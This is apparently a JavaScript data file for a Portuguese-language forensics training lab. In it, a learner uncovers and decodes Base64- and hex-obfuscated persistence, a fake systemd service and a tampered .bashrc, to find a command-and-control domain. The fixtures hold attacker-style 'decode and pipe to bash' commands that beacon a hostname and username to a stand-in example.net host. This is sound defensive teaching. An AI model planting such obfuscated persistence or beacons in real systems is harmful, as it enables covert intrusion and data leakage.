/* Cyber Visual — data/labs/forense-ofuscacao.js
   Análise de malware e forense, lab 4: persistência ofuscada (serviço do systemd e .bashrc com Base64,
   uma e duas camadas, e hexadecimal), decodificada com grep -o, base64 -d e xxd -r -p, até o domínio de C2.
   O código "malicioso" só faz um curl para um domínio reservado (example.net) e descarta a resposta.
   Usa js/forense.js (cfg.forense) para o redirecionamento >> no registro dos IOCs. Formato: ver data/labs/terminal.js. */
window.LABS = window.LABS || [];
(function () {
  /* serviço: Base64 de um script que monta o domínio a partir de hexadecimal (o decodificado está no comentário do lab) */
  const B64_SVC = 'IyEvYmluL2Jhc2gKIyBzbmFwZCBtZXRyaWNzCkg9JChlY2hvIDcyNjU2YzYxNzkyZTYzNjQ2ZTJkNzU3MDY0NjE3NDY1MmU2NTc4NjE2ZDcwNmM2NTJlNmU2NTc0IHwgeHhkIC1yIC1wKQpQPTg0NDMKd2hpbGUgOjsgZG8KICBjdXJsIC1mc2sgImh0dHBzOi8vJEg6JFAvaGI/aD0kKGhvc3RuYW1lKSIgLW8gL2Rldi9udWxsCiAgc2xlZXAgMzAwCmRvbmUK';
  /* .bashrc: Base64 de Base64 de um curl para o mesmo domínio */
  const B64_RC = 'WTNWeWJDQXRabk5ySUNKb2RIUndjem92TDNKbGJHRjVMbU5rYmkxMWNHUmhkR1V1WlhoaGJYQnNaUzV1WlhRNk9EUTBNeTlyUDNVOUpGVlRSVklpSUMxdklDOWtaWFl2Ym5Wc2JBbz0=';
  const BASHRC = '# ~/.bashrc: executed by bash(1) for non-login shells.\n\ncase $- in\n    *i*) ;;\n      *) return;;\nesac\n\nHISTCONTROL=ignoreboth\nshopt -s histappend\nHISTSIZE=1000\nHISTFILESIZE=2000\n\nalias ll=\'ls -alF\'\nalias la=\'ls -A\'\n\nif [ -f ~/.bash_aliases ]; then\n    . ~/.bash_aliases\nfi\n';
  const RE_B64 = "'[A-Za-z0-9+/=]\\{40,\\}'";
  window.LABS.push({
    id: 'forense-ofuscacao', mod: 'forense', n: 4, ic: 'unlock',
    title: 'Persistência ofuscada',
    lede: 'O cron do snapd-helper era só uma das portas. O invasor do srv-app deixou outras, escondidas em Base64 para não aparecer numa busca por “curl” ou “http”. Ache, decodifique camada por camada e descubra o domínio de comando e controle para bloquear.',
    min: 25, lvl: 'Avançado',
    cmds: ['sudo grep -rl', 'cat', 'grep -o', 'base64 -d', 'xxd -r -p', 'sudo tail', 'echo'],
    cfg: {
      user: 'lia', host: 'srv-app', sudo: true, forense: true,
      users: {
        lia: { uid: 1000, groups: ['lia', 'adm', 'sudo'], home: '/home/lia' },
        suporte: { uid: 1001, groups: ['suporte', 'sudo'], home: '/home/suporte' }
      },
      dirs: {
        '/home/suporte': { owner: 'suporte', mode: '750', ts: '2026-12-02 23:04:40.551277193' },
        '/etc/systemd/system': { owner: 'root', ts: { m: '2026-12-02 22:56:48.902114775', b: '2026-04-11 10:14:03.512770431' } },
        '/home/lia/caso-0412': { owner: 'lia', ts: '2026-12-03 08:05:40.310992114' }
      },
      files: {
        '/etc/systemd/system/snapd-metrics.service': { c: `[Unit]\nDescription=Snap Daemon Metrics\nAfter=network-online.target\n\n[Service]\nType=simple\nExecStart=/bin/bash -c 'echo ${B64_SVC} | base64 -d | bash'\nRestart=always\nRestartSec=300\n\n[Install]\nWantedBy=multi-user.target\n`, ts: { m: '2026-12-02 22:56:48.902114775' } },
        '/etc/systemd/system/sshd.service': { c: '[Unit]\nDescription=OpenBSD Secure Shell server\nAfter=network.target auditd.service\n\n[Service]\nExecStartPre=/usr/sbin/sshd -t\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\nRestart=on-failure\n\n[Install]\nWantedBy=multi-user.target\n', ts: '2026-04-11 10:20:31.000000000' },
        '/etc/cron.d/snapd-refresh': { c: '# atualizações do snap\n*/10 * * * * root /usr/local/sbin/snapd-helper --sync >/dev/null 2>&1\n', ts: '2026-12-02 22:53:02.118734520' },
        '/etc/profile.d/bash_completion.sh': { c: '# shellcheck shell=sh disable=SC1091,SC2039,SC2166\nif [ "x${BASH_VERSION-}" != x -a "x${PS1-}" != x -a "x${BASH_COMPLETION_VERSINFO-}" = x ]; then\n    if [ -r /usr/share/bash-completion/bash_completion ]; then\n        . /usr/share/bash-completion/bash_completion\n    fi\nfi\n', ts: '2025-02-14 09:12:00.000000000' },
        '/home/suporte/.bashrc': { c: BASHRC + `(echo ${B64_RC} | base64 -d | base64 -d | bash) >/dev/null 2>&1 &\n`, owner: 'suporte', mode: '644', ts: { m: '2026-12-02 22:58:15.330790126', b: '2026-05-20 09:31:12.640218305' } },
        '/home/lia/.bashrc': { c: BASHRC, ts: '2026-09-01 10:00:00.000000000' },
        '/home/lia/caso-0412/iocs.txt': { c: '# IOCs do caso 0412 (srv-app), para o firewall, o proxy e o SIEM\n198.51.100.61\n/usr/local/sbin/snapd-helper\n/etc/cron.d/snapd-refresh\n', owner: 'lia', ts: '2026-12-03 08:58:20.770431908' }
      },
      services: { 'snapd-metrics': { d: 'Snap Daemon Metrics', en: true, act: true, pid: 40571, since: 'Wed 2026-12-02 22:56:52 -03; 10h ago', unit: '/etc/systemd/system/snapd-metrics.service', exec: `/bin/bash -c echo ${B64_SVC.slice(0, 24)}… | base64 -d | bash` } },
      procs: [{ pid: 40571, user: 'root', cmd: `/bin/bash -c echo ${B64_SVC} | base64 -d | bash`, start: 'Dec02' }]
    },
    tasks: [
      { t: 'Caçar o padrão', sol: "sudo grep -rl 'base64 -d' /etc /home",
        d: 'Ofuscar não é esconder: o código precisa se decodificar para rodar, e o comando que decodifica fica à vista. Procure quem chama <code>base64 -d</code> nos lugares clássicos de persistência (serviços, cron, perfis do shell): <code>sudo grep -rl \'base64 -d\' /etc /home</code> (<code>-r</code> entra nas pastas, <code>-l</code> mostra só o nome do arquivo). Dois arquivos aparecem.',
        hint: "sudo grep -rl 'base64 -d' /etc /home",
        ok: c => c.ok && /^(sudo )?grep\b.*-\w*[rR]/.test(c.line) && /snapd-metrics\.service/.test(c.out) && /\/home\/suporte\/\.bashrc/.test(c.out) },
      { t: 'O serviço falso', sol: 'cat /etc/systemd/system/snapd-metrics.service',
        d: 'Leia o primeiro: <code>cat /etc/systemd/system/snapd-metrics.service</code>. É um serviço do systemd que sobe com a máquina e se reinicia se cair (<code>Restart=always</code>). A linha <code>ExecStart</code> pega um bloco enorme de letras e números, decodifica com <code>base64 -d</code> e entrega para o <code>bash</code> executar. <b>Base64 não é criptografia</b>: é só uma forma de escrever bytes com 64 caracteres, e qualquer um desfaz.',
        hint: 'cat /etc/systemd/system/snapd-metrics.service',
        ok: c => c.ok && /^(sudo )?(cat|less|more)\b.*snapd-metrics\.service/.test(c.line) },
      { t: 'Recortar o bloco', sol: `grep -o ${RE_B64} /etc/systemd/system/snapd-metrics.service`,
        d: `Em vez de copiar o bloco com o mouse, recorte com o <code>grep -o</code>, que mostra só o trecho que casou. Base64 usa letras, números, <code>+</code>, <code>/</code> e <code>=</code>; peça 40 ou mais seguidos: <code>grep -o ${RE_B64} /etc/systemd/system/snapd-metrics.service</code>.`,
        hint: `grep -o ${RE_B64} /etc/systemd/system/snapd-metrics.service`,
        ok: c => c.ok && /^grep\b.*-\w*o/.test(c.line) && c.out.trim() === B64_SVC },
      { t: 'Primeira camada', sol: `grep -o ${RE_B64} /etc/systemd/system/snapd-metrics.service | base64 -d`,
        d: 'Agora ligue o recorte no decodificador: repita o comando anterior (seta ↑) e acrescente <code>| base64 -d</code> no fim. Aparece um script: um laço que, a cada 5 minutos, avisa o servidor do atacante que a máquina está viva (<b>beacon</b>). Mas o endereço não está escrito: ele é montado na hora a partir de uma sequência hexadecimal, passada pelo <code>xxd -r -p</code>.',
        hint: `grep -o ${RE_B64} /etc/systemd/system/snapd-metrics.service | base64 -d`,
        ok: c => c.ok && /base64 -(d|D)|base64 --decode/.test(c.line) && /xxd -r -p/.test(c.out) },
      { t: 'Segunda camada: hexadecimal', sol: 'echo 72656c61792e63646e2d7570646174652e6578616d706c652e6e6574 | xxd -r -p',
        d: 'Cada par de dígitos hexadecimais é um byte: <code>72</code> é “r”, <code>65</code> é “e”, e assim por diante. Converta de volta para texto com o mesmo comando que o script usa: <code>echo 72656c61792e63646e2d7570646174652e6578616d706c652e6e6574 | xxd -r -p</code> (copie a sequência da saída anterior).',
        hint: 'echo SEQUENCIA-HEX | xxd -r -p',
        ok: c => c.ok && /xxd\b.*-r/.test(c.line) && /relay\.cdn-update\.example\.net/.test(c.out) },
      { t: 'Duas camadas no .bashrc', sol: `sudo grep -o ${RE_B64} /home/suporte/.bashrc | base64 -d | base64 -d`,
        d: 'O segundo arquivo é o <code>~/.bashrc</code> da conta suporte, que roda toda vez que alguém abre um terminal com ela. Veja a última linha (<code>sudo tail -n 1 /home/suporte/.bashrc</code>): ali o Base64 foi aplicado <b>duas vezes</b>, por isso o <code>base64 -d | base64 -d</code>. Decodifique as duas camadas de uma vez: <code>sudo grep -o ' + RE_B64 + ' /home/suporte/.bashrc | base64 -d | base64 -d</code>. Mesmo domínio, outra porta de entrada.',
        hint: `sudo grep -o ${RE_B64} /home/suporte/.bashrc | base64 -d | base64 -d`,
        ok: c => c.ok && /bashrc/.test(c.line) && /^curl .*relay\.cdn-update\.example\.net/.test(c.out.trim()) },
      { t: 'Registrar o IOC', sol: 'echo relay.cdn-update.example.net >> ~/caso-0412/iocs.txt',
        d: 'Acrescente o domínio à lista de IOCs do caso com <code>&gt;&gt;</code> (acrescenta no fim; um <code>&gt;</code> só apagaria o que já estava lá): <code>echo relay.cdn-update.example.net &gt;&gt; ~/caso-0412/iocs.txt</code>. Confira com <code>cat ~/caso-0412/iocs.txt</code>. Essa lista vai para o bloqueio de DNS e do proxy e vira busca no SIEM, para achar outras máquinas que falaram com o mesmo servidor.',
        hint: 'echo relay.cdn-update.example.net >> ~/caso-0412/iocs.txt (se usou um > só por engano, a lista perdeu o IP: acrescente de novo com echo 198.51.100.61 >> ~/caso-0412/iocs.txt)',
        ok: c => { const n = c.sh.node('/home/lia/caso-0412/iocs.txt'); return !!n && /^relay\.cdn-update\.example\.net$/m.test(n.c) && /^198\.51\.100\.61$/m.test(n.c); } },
      { t: 'Enviar a flag', sol: 'submit CV{relay.cdn-update.example.net}', flag: true,
        d: 'Qual é o domínio de comando e controle (C2) que as duas persistências usam? Envie: <code>submit CV{dominio}</code>.',
        hint: 'É o nome que saiu do xxd -r -p e do .bashrc decodificado.',
        ok: c => /^CV\{relay\.cdn-update\.example\.net\}$/i.test(c.flag) }
    ],
    end: 'Você desmontou duas persistências ofuscadas: um <b>serviço do systemd</b> com o script em Base64 e o domínio em hexadecimal, e uma linha no <b>.bashrc</b> com Base64 aplicado duas vezes. As duas falam com <b>relay.cdn-update.example.net</b>, na porta 8443, o mesmo provedor do <b>cdn-update.example.net</b> do NotaLoader. Isso indica infraestrutura em comum, provavelmente o mesmo operador (atribuição exige mais evidência). A ofuscação engana uma busca por “curl” ou “http”, mas deixa sinais próprios: <code>base64 -d | bash</code>, blocos longos de texto aleatório e serviços com nomes que imitam o sistema. A contenção remove as três persistências (cron, serviço e .bashrc), troca a senha da conta suporte e bloqueia o domínio e o IP, sempre depois de preservar as evidências.'
  });
})();
